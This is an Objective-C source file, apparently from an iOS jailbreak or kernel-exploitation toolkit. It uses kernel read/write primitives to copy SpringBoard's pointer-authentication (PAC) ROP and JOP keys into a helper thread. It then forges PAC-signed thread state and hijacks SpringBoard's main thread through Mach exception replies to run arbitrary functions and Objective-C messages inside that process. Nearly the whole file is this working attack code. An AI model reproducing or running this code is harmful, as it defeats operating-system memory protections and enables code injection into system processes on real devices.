        if (error) *error = RCError(34, @"PAC signer was not fully prepared");
        return NO;
    }
    RCDuoThreadState state = {0};
    mach_msg_type_number_t stateCount = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(signer->thread, ARM_THREAD_STATE64,
        (thread_state_t)&state, &stateCount);
    if (kr != KERN_SUCCESS || stateCount != ARM_THREAD_STATE64_COUNT) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"prepared PAC helper thread_get_state failed: 0x%x count=%u",
            kr, stateCount]);
        return NO;
    }
    state.sp = (uint64_t)(uintptr_t)signer->stack + 0x2000;
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-pac-signer-no-ptrauth-state"])
        state.flags |= UINT32_C(0x1);
    // The thread-state PAC modifier includes the state flags' user
    // diversifier. Signing with a fixed modifier killed run 50 at the gadget
    // PC before it could write either value. Use the SDK setters and a valid
    // return trampoline that deliberately faults at 0x401 after the gadget.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState),
                   "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    void (*gadgetFptr)(void) = RCDuoPACPairGadget;
    void (*trapFptr)(void) = RCDuoPACReturnTrap;
    arm_thread_state64_set_pc_fptr(signedState, gadgetFptr);
    arm_thread_state64_set_lr_fptr(signedState, trapFptr);
    memcpy(&state, &signedState, sizeof(state));
    signer->signedValues[0] = 0;
    signer->signedValues[1] = 0;
    state.x[16] = first & kDuoUserVAMask;
    state.x[17] = firstModifier;
    state.x[20] = second & kDuoUserVAMask;
    state.x[21] = secondModifier;
    state.x[22] = (uint64_t)(uintptr_t)&signer->signedValues[0];
    kr = thread_set_state(signer->thread, ARM_THREAD_STATE64,
        (thread_state_t)&state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"prepared PAC helper thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!RCWrite64(signer->kernelThread +
                       kKRWDuoRemoteCallOffsetsCurrent.thread_options,
                   signer->originalOptions, error,
                   @"PAC helper options restore")) {
        return NO;
    }
    signer->optionsMarked = NO;
    kr = thread_resume(signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(37, @"PAC helper resume failed");
        return NO;
    }
    signer->resumed = YES;
    RCDuoExceptionMessage message = {0};
    if (!RCWaitException(signer->exceptionPort, &message, 3000, error,
                         @"PAC helper")) return NO;
    *signedFirst = signer->signedValues[0];
    *signedSecond = signer->signedValues[1];
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    BOOL validReturnTrap = message.exception == EXC_BAD_ACCESS &&
        message.codeCount >= 2 && message.code[1] == UINT64_C(0x401);
    if (!validReturnTrap ||
        (*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"PAC helper signature mismatch: exception=%u code1=0x%016llx state_count=%u pc=0x%016llx lr=0x%016llx flags=0x%x mem16=0x%016llx mem20=0x%016llx state16=0x%016llx state20=0x%016llx expected16=0x%016llx expected20=0x%016llx",
            message.exception, message.codeCount >= 2 ? message.code[1] : 0,
            message.oldStateCount, message.state.pc, message.state.lr,
            message.state.flags, *signedFirst, *signedSecond,
            message.state.x[16], message.state.x[20],
            strippedFirst, strippedSecond]);
        return NO;
    }
    return YES;
}

static BOOL RCComputePACAndJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error) {
    if (!signer->cooperative) {
        if (error) *error = RCError(106,
            @"JOP hash oracle requires the cooperative signer");
        return NO;
    }
    return RCExecuteCooperativePACSignerWithJOPHashes(
        signer, first, firstModifier, second, secondModifier,
        originalHashInputs, redirectedHashInputs,
        signedFirst, signedSecond, originalJOPHash, redirectedJOPHash,
        error);
}

static uint64_t RCBlendDiscriminator(uint32_t flags, uint64_t discriminator) {
    return ((uint64_t)flags & UINT64_C(0xff000000)) | discriminator;
}

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic uint64_t signedValue;
} RCDuoRunningPACProbe;

static void *RCDuoRunningPACProbeThread(void *rawContext) {
    RCDuoRunningPACProbe *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    while (atomic_load_explicit(&context->phase, memory_order_acquire) < 2)
        __asm__ volatile("yield");
    uint64_t value = UINT64_C(0x401);
    uint64_t modifier = UINT64_C(0x7481000000000000);
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac10230\n"
        "mov %[value], x16\n"
        : [value] "+r"(value)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    atomic_store_explicit(&context->signedValue, value,
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 3, memory_order_release);
    for (;;) RCDuoCoopSleep(10000);
}

static BOOL RCRunningPACProbe(uint64_t selfTask, uint64_t ropKey,
                              uint64_t jopKey, krw_log_block_t logger,
                              NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    RCDuoRunningPACProbe *context = calloc(1, sizeof(*context));
    if (!context) {
        if (error) *error = RCError(87, @"running signer context allocation failed");
        return NO;
    }
    pthread_t pthread;
    int createResult = pthread_create(&pthread, NULL,
                                      RCDuoRunningPACProbeThread, context);
    if (createResult != 0) {
        free(context);
        if (error) *error = RCError(87, @"running signer pthread_create failed");
        return NO;
    }
    pthread_detach(pthread);
    BOOL passed = NO;
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t helperThread = 0, verifiedRop = 0, verifiedJop = 0;
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 1) break;
        usleep(10000);
    }
    helperMach = atomic_load_explicit(&context->threadPort,
                                       memory_order_acquire);
    if (!MACH_PORT_VALID(helperMach) ||
        !RCResolvePortKobject(selfTask, helperMach, &helperThread, error) ||
        !RCWrite64(helperThread + o->thread_rop_pid, ropKey, error,
                   @"running signer ROP key") ||
        !RCWrite64(helperThread + o->thread_jop_pid, jopKey, error,
                   @"running signer JOP key") ||
        !RCRead64(helperThread + o->thread_rop_pid, &verifiedRop, error,
                  @"running signer ROP key readback") ||
        !RCRead64(helperThread + o->thread_jop_pid, &verifiedJop, error,
                  @"running signer JOP key readback") ||
        verifiedRop != ropKey || verifiedJop != jopKey) {
        if (error && !*error) *error = RCError(88,
            @"running signer key readback mismatch");
        goto cleanup;
    }
    RCLog(logger,
          @"RC DUO PAC_RUNNING keys_verified=1 helper=0x%016llx",
          helperThread);
    usleep(200000);
    atomic_store_explicit(&context->phase, 2, memory_order_release);
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 3) break;
        usleep(10000);
    }
    uint64_t result = atomic_load_explicit(&context->signedValue,
                                            memory_order_acquire);
    uint64_t local = RCLocalPACIA(UINT64_C(0x401),
                                   UINT64_C(0x7481000000000000));
    passed = atomic_load_explicit(&context->phase,
                                   memory_order_acquire) == 3 &&
             (result & kDuoUserVAMask) == UINT64_C(0x401) &&
             result != local;
    RCLog(logger,
          @"RC DUO PAC_RUNNING completed=%d different_from_local=%d signed=0x%016llx",
          atomic_load_explicit(&context->phase,
                               memory_order_acquire) == 3,
          result != local, result);
    if (!passed && error) *error = RCError(89,
        @"running signer did not produce a distinct target-key signature");
cleanup:
    if (MACH_PORT_VALID(helperMach)) {
        thread_terminate(helperMach);
        mach_port_deallocate(mach_task_self(), helperMach);
    }
    // The detached thread is no longer runnable after thread_terminate.
    free(context);
    return passed;
}

static void *RCDuoCooperativePACThread(void *rawContext) {
    RCDuoCoopPACContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    for (;;) {
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) != 2) {
            RCDuoCoopCheckStop(context);
            RCDuoCoopSleep(RCDuoCoopIdleMs);
        }
        uint64_t first = atomic_load_explicit(&context->first,
                                               memory_order_relaxed);
        uint64_t firstModifier = atomic_load_explicit(
            &context->firstModifier, memory_order_relaxed);
        uint64_t second = atomic_load_explicit(&context->second,
                                                memory_order_relaxed);
        uint64_t secondModifier = atomic_load_explicit(
            &context->secondModifier, memory_order_relaxed);
        __asm__ volatile(
            "mov x16, %[first]\n"
            "mov x17, %[firstModifier]\n"
            ".long 0xdac10230\n"
            "mov %[first], x16\n"
            "mov x20, %[second]\n"
            "mov x21, %[secondModifier]\n"
            ".long 0xdac102b4\n"
            "mov %[second], x20\n"
            : [first] "+r"(first), [second] "+r"(second)
            : [firstModifier] "r"(firstModifier),
              [secondModifier] "r"(secondModifier)
            : "x16", "x17", "x20", "x21");
        atomic_store_explicit(&context->signedFirst, first,
                              memory_order_relaxed);
        atomic_store_explicit(&context->signedSecond, second,
                              memory_order_relaxed);
        if (context->computeJOPHashes) {
            context->originalJOPHash = RCComputeThreadStateJOPHash(
                &context->originalHashInputs);
            context->redirectedJOPHash = RCComputeThreadStateJOPHash(
                &context->redirectedHashInputs);
        }
        atomic_store_explicit(&context->phase, 3, memory_order_release);
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) == 3)
            RCDuoCoopSleep(RCDuoCoopIdleMs);
    }
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if ((ropKey | jopKey) == 0) {
        if (error) *error = RCError(56, @"target PAC keys were both zero");
        return NO;
    }
    signer->cooperative = calloc(1, sizeof(*signer->cooperative));
    if (!signer->cooperative) {
        if (error) *error = RCError(87,
            @"cooperative signer context allocation failed");
        return NO;
    }
    pthread_t pthread;
    int createResult = pthread_create(&pthread, NULL,
        RCDuoCooperativePACThread, signer->cooperative);
    if (createResult != 0) {
        if (error) *error = RCError(87,
            @"cooperative signer pthread_create failed");
        return NO;
    }
    pthread_detach(pthread);
    signer->cooperativeCreated = YES;
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&signer->cooperative->phase,
                                 memory_order_acquire) == 1) break;
        usleep(10000);
    }
    signer->thread = atomic_load_explicit(
        &signer->cooperative->threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(signer->thread)) {
        if (error) *error = RCError(87,
            @"cooperative signer thread did not publish its port");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) return NO;
    uint64_t originalRopKey = 0;
    uint64_t verifiedRopKey = 0, verifiedJopKey = 0;
    if (!RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &originalRopKey, error,
                  @"cooperative signer original ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_rop_pid, ropKey,
                   error, @"cooperative signer ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_jop_pid, jopKey,
                   error, @"cooperative signer JOP key") ||
        !RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &verifiedRopKey, error,
                  @"cooperative signer ROP key readback") ||
        !RCRead64(signer->kernelThread + o->thread_jop_pid,
                  &verifiedJopKey, error,
                  @"cooperative signer JOP key readback") ||
        verifiedRopKey != ropKey || verifiedJopKey != jopKey) {
        if (error && !*error) *error = RCError(57,
            @"cooperative signer key readback mismatch");
        return NO;
    }
    /* The PAC keys are loaded on context switch, not by the field stores.
     * Force one stop/resume after the verified transplant so the helper cannot
     * accidentally sign with whichever hardware key happened to be live. */
    kern_return_t switchKR = thread_suspend(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch suspend failed: 0x%x",
            switchKR]);
        return NO;
    }
    switchKR = thread_resume(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch resume failed: 0x%x",
            switchKR]);
        return NO;
    }
    signer->expectDifferent = originalRopKey != ropKey;
    return YES;
}

static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error) {
    return RCExecuteCooperativePACSignerWithJOPHashes(
        signer, first, firstModifier, second, secondModifier,
        NULL, NULL, signedFirst, signedSecond, NULL, NULL, error);
}

static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error) {
    RCDuoCoopPACContext *context = signer->cooperative;
    if (!context || !MACH_PORT_VALID(signer->thread) ||
        atomic_load_explicit(&context->phase, memory_order_acquire) != 1) {
        if (error) *error = RCError(34,
            @"cooperative PAC signer was not prepared");
        return NO;
    }
    BOOL computeJOPHashes = originalHashInputs && redirectedHashInputs &&
        originalJOPHash && redirectedJOPHash;
    if ((originalHashInputs || redirectedHashInputs || originalJOPHash ||
         redirectedJOPHash) && !computeJOPHashes) {
        if (error) *error = RCError(106,
            @"incomplete cooperative JOP hash request");
        return NO;
    }
    atomic_store_explicit(&context->first, first & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->firstModifier, firstModifier,
                          memory_order_relaxed);
    atomic_store_explicit(&context->second, second & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->secondModifier, secondModifier,
                          memory_order_relaxed);
    context->computeJOPHashes = computeJOPHashes;
    if (computeJOPHashes) {
        context->originalHashInputs = *originalHashInputs;
        context->redirectedHashInputs = *redirectedHashInputs;
        context->originalJOPHash = 0;
        context->redirectedJOPHash = 0;
    }
    atomic_store_explicit(&context->phase, 2, memory_order_release);
    for (unsigned tick = 0; tick < 1000; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 3) break;
        usleep(10000);
    }
    if (atomic_load_explicit(&context->phase,
                             memory_order_acquire) != 3) {
        if (error) *error = RCError(58,
            @"cooperative PAC signer did not complete in ten seconds");
        return NO;
    }
    *signedFirst = atomic_load_explicit(&context->signedFirst,
                                        memory_order_acquire);
    *signedSecond = atomic_load_explicit(&context->signedSecond,
                                         memory_order_acquire);
    if (computeJOPHashes) {
        *originalJOPHash = context->originalJOPHash;
        *redirectedJOPHash = context->redirectedJOPHash;
    }
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    uint64_t localSecond = RCLocalPACIA(strippedSecond, secondModifier);
    if ((*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond ||
        (signer->expectDifferent && *signedSecond == localSecond)) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"cooperative PAC signature mismatch: first=0x%016llx second=0x%016llx local_second=0x%016llx target_key_diff=%d",
            *signedFirst, *signedSecond, localSecond,
            signer->expectDifferent]);
        return NO;
    }
    if (computeJOPHashes && (!*originalJOPHash || !*redirectedJOPHash)) {
        if (error) *error = RCError(107,
            @"cooperative JOP hash oracle returned zero");
        return NO;
    }
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    return YES;
}

BOOL krw_duo_pac_signer_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(83,
            @"PAC signer probe requires exact Duo KRW");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner signer;
    RCInitializePACSigner(&signer);
    mach_port_t selfMach = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfThread = 0;
    uint64_t keySourceProc = 0, keySourceThread = 0;
    uint64_t ropKey = 0, jopKey = 0;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL passed = NO;
    BOOL targetKeys = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-pac-signer-target-keys"];
    BOOL runningProbe = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-pac-signer-running-thread"];
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfMach) ||
        !RCResolvePortKobject(selfProc + o->proc_task, selfMach,
                              &selfThread, &operationError) ||
        !RCRead64(selfThread + o->thread_rop_pid, &ropKey,
                  &operationError, @"own ROP key") ||
        !RCRead64(selfThread + o->thread_jop_pid, &jopKey,
                  &operationError, @"own JOP key") ||
        (ropKey | jopKey) == 0) goto cleanup;
    if (targetKeys) {
        pid_t targetPID = RCTargetPIDFromArguments();
        char targetName[17] = {0};
        if (targetPID < 0 ||
            !RCResolveProcByPID(targetPID, info.kernelSlide,
                                &keySourceProc, &operationError) ||
            !RCRead(keySourceProc + o->proc_name, targetName,
                    sizeof(targetName) - 1, &operationError,
                    @"signer key-source proc name") ||
            strcmp(targetName, "SpringBoard") != 0 ||
            !RCReadPointer(keySourceProc + o->proc_task + o->task_threads,
                           &keySourceThread, &operationError,
                           @"signer key-source first thread") ||
            !RCRead64(keySourceThread + o->thread_rop_pid, &ropKey,
                      &operationError, @"signer target ROP key") ||
            !RCRead64(keySourceThread + o->thread_jop_pid, &jopKey,
                      &operationError, @"signer target JOP key") ||
            (ropKey | jopKey) == 0) {
            if (!operationError) operationError = RCError(86,
                @"PAC signer target key source was not SpringBoard");
            goto cleanup;
        }
    }
    RCLog(logger,
        @"RC DUO PAC_SIGNER_PREFLIGHT prepared_keys=1 target_keys=%d thread=0x%016llx",
        targetKeys, selfThread);
    if (runningProbe) {
        passed = RCRunningPACProbe(selfProc + o->proc_task,
                                   ropKey, jopKey, logger,
                                   &operationError);
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfProc + o->proc_task, ropKey, jopKey,
                            &signer, &operationError)) goto cleanup;
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(84, @"PAC signer getpid symbol missing");
        goto cleanup;
    }
    passed = RCExecutePACSigner(
        &signer, (uint64_t)(uintptr_t)getpidSymbol,
        UINT64_C(0x7481000000000000), UINT64_C(0x401),
        UINT64_C(0x77d3000000000000), &signedPC, &signedLR,
        &operationError);
    RCLog(logger,
        @"RC DUO PAC_SIGNER_PREFLIGHT pass=%d pc=0x%016llx lr=0x%016llx",
        passed, signedPC, signedLR);

cleanup:
    if (signer.optionsMarked &&
        RCWrite64(signer.kernelThread + o->thread_options,
                  signer.originalOptions, NULL,
                  @"PAC signer probe options restore")) {
        signer.optionsMarked = NO;
    }
    BOOL quiesced = RCQuiesceTransport(
        kRCDuoHelperTransportTimeoutMs, logger, &operationError, @"pac-signer-probe");
    if (quiesced && !signer.optionsMarked)
        RCDestroyPACSigner(&signer);
    else {
        RCLog(logger,
            @"RC DUO PAC_SIGNER_PREFLIGHT quarantined=1 reboot_required=1");
        RCDuoParkPACSigner(&signer, logger);
    }
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    if ((!passed || !quiesced || signer.optionsMarked) && error)
        *error = operationError ?: RCError(85,
            @"PAC signer probe did not complete");
    return passed && quiesced && !signer.optionsMarked;
}

enum {
    RCDuoOverlaySpillBytes = 80,
    RCDuoOverlayTableMax = 0x140,
    RCDuoOverlayPhasePauseSeconds = 12,
};

static BOOL RCDuoTranslateSharedCacheAddress(
    RCDuoPACSigner *signer, uint64_t localAddress,
    BOOL requireImageSlide, uint64_t *targetAddress,
    NSError **error, NSString *label) {
    uint64_t canonical = localAddress & kDuoUserVAMask;
    uint32_t localSlide = signer->localSharedCacheSlide;
    uint32_t targetSlide = signer->targetSharedCacheSlide;
    if (!canonical || localSlide == UINT32_MAX ||
        targetSlide == UINT32_MAX ||
        (localSlide & 0x3fff) != 0 || (targetSlide & 0x3fff) != 0 ||
        canonical < localSlide) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"invalid shared-cache mapping for %@", label]);
        return NO;
    }
    if (requireImageSlide) {
        intptr_t imageSlide = 0;
        if (!RCDyldSlideForAddress(
                (const void *)(uintptr_t)canonical, &imageSlide) ||
            imageSlide < 0 || (uint64_t)imageSlide > UINT32_MAX ||
            (uint32_t)imageSlide != localSlide) {
            if (error) *error = RCError(164, [NSString stringWithFormat:
                @"%@ was not in the expected local shared cache", label]);
            return NO;
        }
    }
    uint64_t translated = canonical - localSlide + targetSlide;
    if (!translated || translated > kDuoUserVAMask) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"translated shared-cache address was invalid for %@", label]);
        return NO;
    }
    *targetAddress = translated;
    return YES;
}

static BOOL RCDuoTimingEnabled(void) {
    static int enabled = -1;
    if (enabled < 0) {
        /* "SamaeTerminusDuoTiming" has no UI; Settings -> Verbose logging
         * ("VerboseLoggingEnabled") is the switch people actually have. */
        NSUserDefaults *defaults = [NSUserDefaults standardUserDefaults];
        enabled = ([defaults boolForKey:@"SamaeTerminusDuoTiming"] ||
                   [defaults boolForKey:@"VerboseLoggingEnabled"]) ? 1 : 0;
    }
    return enabled == 1;
}

/* Per-dispatch phase totals, summed by the general session for each command
 * so a log shows where a tweak's time goes (see RC DUO GENERAL_CMD). Only the
 * general-session thread dispatches while a command runs. */
typedef struct {
    unsigned calls;
    double totalMs, translateMs, prepareMs, replyMs, waitMs;
} RCDuoDispatchTotals;
static RCDuoDispatchTotals gRCDuoDispatchTotals;
/* x1 at the return trap of the last successful dispatch (pair-load reads). */
static uint64_t gRCDuoLastReturnX1;

static BOOL RCDuoRemoteDispatch(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t function, const uint64_t *arguments, NSUInteger argumentCount,
    const uint64_t *calleeSavedData, NSUInteger calleeSavedCount,
    uint64_t *result, krw_log_block_t logger, NSError **error,
    NSString *label) {
    BOOL timing = RCDuoTimingEnabled();
    CFAbsoluteTime timingStart = timing ? CFAbsoluteTimeGetCurrent() : 0;
    if (!*pendingActive || !function || argumentCount > 8 ||
        calleeSavedCount > 10) {
        if (error) *error = RCError(160,
            [NSString stringWithFormat:@"invalid remote dispatch %@", label]);
        return NO;
    }

    uint64_t targetFunction = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            signer, function, YES, &targetFunction, error, label)) {
        return NO;
    }
    CFAbsoluteTime timingTranslated = timing ? CFAbsoluteTimeGetCurrent() : 0;
    RCDuoThreadState state = pending->state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauth =
        (state.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauth) {
        /* The exact x1 kernel's machine-thread flag makes the state converter
         * copy these canonical values without cross-task PAC authentication.
         * The callee's own PACIBSP/RETAB pair signs and authenticates the raw
         * 0x401 LR normally. */
        signedPC = targetFunction;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(signer, targetFunction, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR, error)) {
            return NO;
        }
    }
    state.flags &= ~(RCArmThreadState64IBSignedLR |
                     RCArmThreadState64KernelSignedPC |
                     RCArmThreadState64KernelSignedLR);
    state.pc = signedPC;
    state.lr = signedLR;
    memset(state.x, 0, 8 * sizeof(state.x[0]));
    for (NSUInteger index = 0; index < argumentCount; ++index)
        state.x[index] = arguments[index];
    for (NSUInteger index = 0; index < calleeSavedCount; ++index)
        state.x[19 + index] = calleeSavedData[index];

    if (!RCDuoTargetCheck(logger, error, label)) return NO;
    if (gRCDuoHoldLimitActive && RCDuoHeldSeconds() > RCDuoHoldLimitSeconds) {
        atomic_store(&gRCDuoTargetLoss, KRWDuoSessionLossHeldTooLong);
        if (error) *error = RCError(232, [NSString stringWithFormat:
            @"%@ refused: SpringBoard's main thread was held for %.0f seconds",
            label, RCDuoHeldSeconds()]);
        return NO;
    }
    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, label, logger, error)) {
        return NO;
    }
    CFAbsoluteTime timingPrepared = timing ? CFAbsoluteTimeGetCurrent() : 0;
    if (!RCReplyException(pending, &state, error, label)) {
        return NO;
    }
    CFAbsoluteTime timingReplied = timing ? CFAbsoluteTimeGetCurrent() : 0;
    *pendingActive = NO;

    RCDuoExceptionMessage next = {0};
    if (!RCDuoWaitReturn(exceptionPort, &next, logger, error, label))
        return NO;
    CFAbsoluteTime timingWaited = timing ? CFAbsoluteTimeGetCurrent() : 0;
    if (timing) {
        gRCDuoDispatchTotals.calls++;
        gRCDuoDispatchTotals.totalMs += (timingWaited - timingStart) * 1000.0;
        gRCDuoDispatchTotals.translateMs +=
            (timingTranslated - timingStart) * 1000.0;
        gRCDuoDispatchTotals.prepareMs +=
            (timingPrepared - timingTranslated) * 1000.0;
        gRCDuoDispatchTotals.replyMs +=
            (timingReplied - timingPrepared) * 1000.0;
        gRCDuoDispatchTotals.waitMs += (timingWaited - timingReplied) * 1000.0;
        RCLog(logger,
            @"RC DUO PHASE label=%@ total_ms=%.1f translate_ms=%.1f prepare_ms=%.1f reply_ms=%.1f wait_ms=%.1f",
            label,
            (timingWaited - timingStart) * 1000.0,
            (timingTranslated - timingStart) * 1000.0,
            (timingPrepared - timingTranslated) * 1000.0,
            (timingReplied - timingPrepared) * 1000.0,
            (timingWaited - timingReplied) * 1000.0);
    }
    *pending = next;
    *pendingActive = YES;
    BOOL valid = next.exception == EXC_BAD_ACCESS && next.codeCount >= 2 &&
        next.code[1] == UINT64_C(0x401);
    RCLog(logger,
        @"RC DUO CALL call=%@ mode=%@ function=0x%016llx return=0x%016llx exception=%u code1=0x%016llx valid=%d",
        label, noPtrauth ? @"no-ptrauth" : @"signed",
        targetFunction, next.state.x[0], next.exception,
        next.codeCount >= 2 ? next.code[1] : 0, valid);
    if (!valid) {
        if (error) *error = RCError(161, [NSString stringWithFormat:
            @"remote call %@ did not reach the return sentinel", label]);
        return NO;
    }
    if (result) *result = next.state.x[0];
    gRCDuoLastReturnX1 = next.state.x[1];
    return YES;
}

static uint64_t RCDuoClass(RCDuoPACSigner *signer, const char *name) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
    });
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)objc_getClass(name), NO,
        &target, NULL, [NSString stringWithFormat:@"class:%s", name]);
    return target;
}

static uint64_t RCDuoSelector(RCDuoPACSigner *signer, const char *name) {
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)sel_registerName(name), NO,
        &target, NULL, [NSString stringWithFormat:@"selector:%s", name]);
    return target;
}

static BOOL RCDuoRemoteMessage(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t receiver, const char *selector,
    NSUInteger argumentCount, uint64_t a1, uint64_t a2, uint64_t a3,
    uint64_t a4, uint64_t *result, krw_log_block_t logger,
    NSError **error) {
    uint64_t arguments[6] = {
        receiver, RCDuoSelector(signer, selector), a1, a2, a3, a4,
    };
    if (!arguments[1]) {
        if (error) *error = RCError(165, [NSString stringWithFormat:
            @"selector translation failed for %s", selector]);
        return NO;
    }
    return RCDuoRemoteDispatch(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, objcMsgSend, arguments, 2 + argumentCount,
        NULL, 0, result, logger, error,
        [NSString stringWithFormat:@"objc:%s", selector]);
}

static BOOL RCDuoRemotePhasePause(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t seconds, uint64_t difftimeFn, uint64_t runLoopFn,
    uint64_t runLoopMode,
    krw_log_block_t logger, NSError **error, NSString *phase) {
    /* On 24A446, entering a nested final commit loop after unhiding the
     * overlay can suspend SpringBoard past its watchdog deadline.  Reject
     * that phase before replying to the pending exception.  The overlay path
     * below commits through SpringBoard's restored outer run loop instead. */
